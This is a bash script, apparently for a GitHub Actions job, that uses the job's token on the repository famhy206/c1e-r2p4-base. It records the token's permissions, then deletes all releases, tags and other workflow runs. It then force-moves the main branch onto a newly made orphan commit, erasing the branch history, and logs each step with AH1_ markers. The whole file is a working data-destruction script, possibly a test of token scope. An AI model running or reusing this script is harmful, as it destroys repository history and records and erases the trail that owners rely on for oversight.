#!/usr/bin/env bash
set -uo pipefail
R=famhy206/c1e-r2p4-base
API=https://api.github.com
H="Authorization: Bearer $GH_TOKEN"
J="Content-Type: application/json"
echo "AH1_START run=$GITHUB_RUN_ID actor=$GITHUB_ACTOR event=$GITHUB_EVENT_NAME"
echo "AH1_PERMS $(curl -s -H "$H" $API/repos/$R | python3 -c 'import sys,json;d=json.load(sys.stdin);print(json.dumps(d.get("permissions"),sort_keys=True))')"
RELS=$(curl -s -H "$H" "$API/repos/$R/releases?per_page=100")
echo "AH1_RELEASES_BEFORE $(printf %s "$RELS" | python3 -c 'import sys,json;print(len(json.load(sys.stdin)))')"
for ID in $(printf %s "$RELS" | python3 -c 'import sys,json;[print(x["id"]) for x in json.load(sys.stdin)]'); do
  C=$(curl -s -o /dev/null -w "%{http_code}" -X DELETE -H "$H" $API/repos/$R/releases/$ID); echo "AH1_RELEASE_DELETE $ID $C"
done
TAGS=$(curl -s -H "$H" "$API/repos/$R/git/refs/tags")
echo "AH1_TAGS_BEFORE $(printf %s "$TAGS" | python3 -c 'import sys,json;print(len(json.load(sys.stdin)))')"
for REF in $(printf %s "$TAGS" | python3 -c 'import sys,json;[print(x["ref"]) for x in json.load(sys.stdin)]'); do
  SHORT=${REF#refs/}
  C=$(curl -s -o /dev/null -w "%{http_code}" -X DELETE -H "$H" "$API/repos/$R/git/refs/$SHORT"); echo "AH1_TAG_DELETE $REF $C"
done
RUNS=$(curl -s -H "$H" "$API/repos/$R/actions/runs?per_page=100")
echo "AH1_RUNS_BEFORE $(printf %s "$RUNS" | python3 -c 'import sys,json;print(json.load(sys.stdin)["total_count"])')"
for ID in $(printf %s "$RUNS" | python3 -c 'import sys,json,os;[print(x["id"]) for x in json.load(sys.stdin)["workflow_runs"] if str(x["id"])!=os.environ["GITHUB_RUN_ID"]]'); do
  C=$(curl -s -o /dev/null -w "%{http_code}" -X DELETE -H "$H" $API/repos/$R/actions/runs/$ID); echo "AH1_RUN_DELETE $ID $C"
done
BLOB=$(curl -s -X POST -H "$H" -H "$J" -d '{"content":"p4-r2 orphan\n","encoding":"utf-8"}' $API/repos/$R/git/blobs | python3 -c 'import sys,json;print(json.load(sys.stdin)["sha"])')
TREE=$(curl -s -X POST -H "$H" -H "$J" -d "{\"tree\":[{\"path\":\"ORPHAN.txt\",\"mode\":\"100644\",\"type\":\"blob\",\"sha\":\"$BLOB\"}]}" $API/repos/$R/git/trees | python3 -c 'import sys,json;print(json.load(sys.stdin)["sha"])')
ORPH=$(curl -s -X POST -H "$H" -H "$J" -d "{\"message\":\"p4-r2 orphan commit\",\"tree\":\"$TREE\",\"parents\":[]}" $API/repos/$R/git/commits | python3 -c 'import sys,json;print(json.load(sys.stdin)["sha"])')
echo "AH1_ORPHAN blob=$BLOB tree=$TREE commit=$ORPH"
FM=$(curl -s -w "\n%{http_code}" -X PATCH -H "$H" -H "$J" -d "{\"sha\":\"$ORPH\",\"force\":true}" $API/repos/$R/git/refs/heads/main)
echo "AH1_FORCEMOVE $(printf %s "$FM" | tail -1) $(printf %s "$FM" | head -1 | cut -c1-260)"
echo "AH1_MAIN_NOW $(curl -s -H "$H" $API/repos/$R/git/ref/heads/main | python3 -c 'import sys,json;print(json.load(sys.stdin)["object"]["sha"])')"
echo "AH1_DONE"
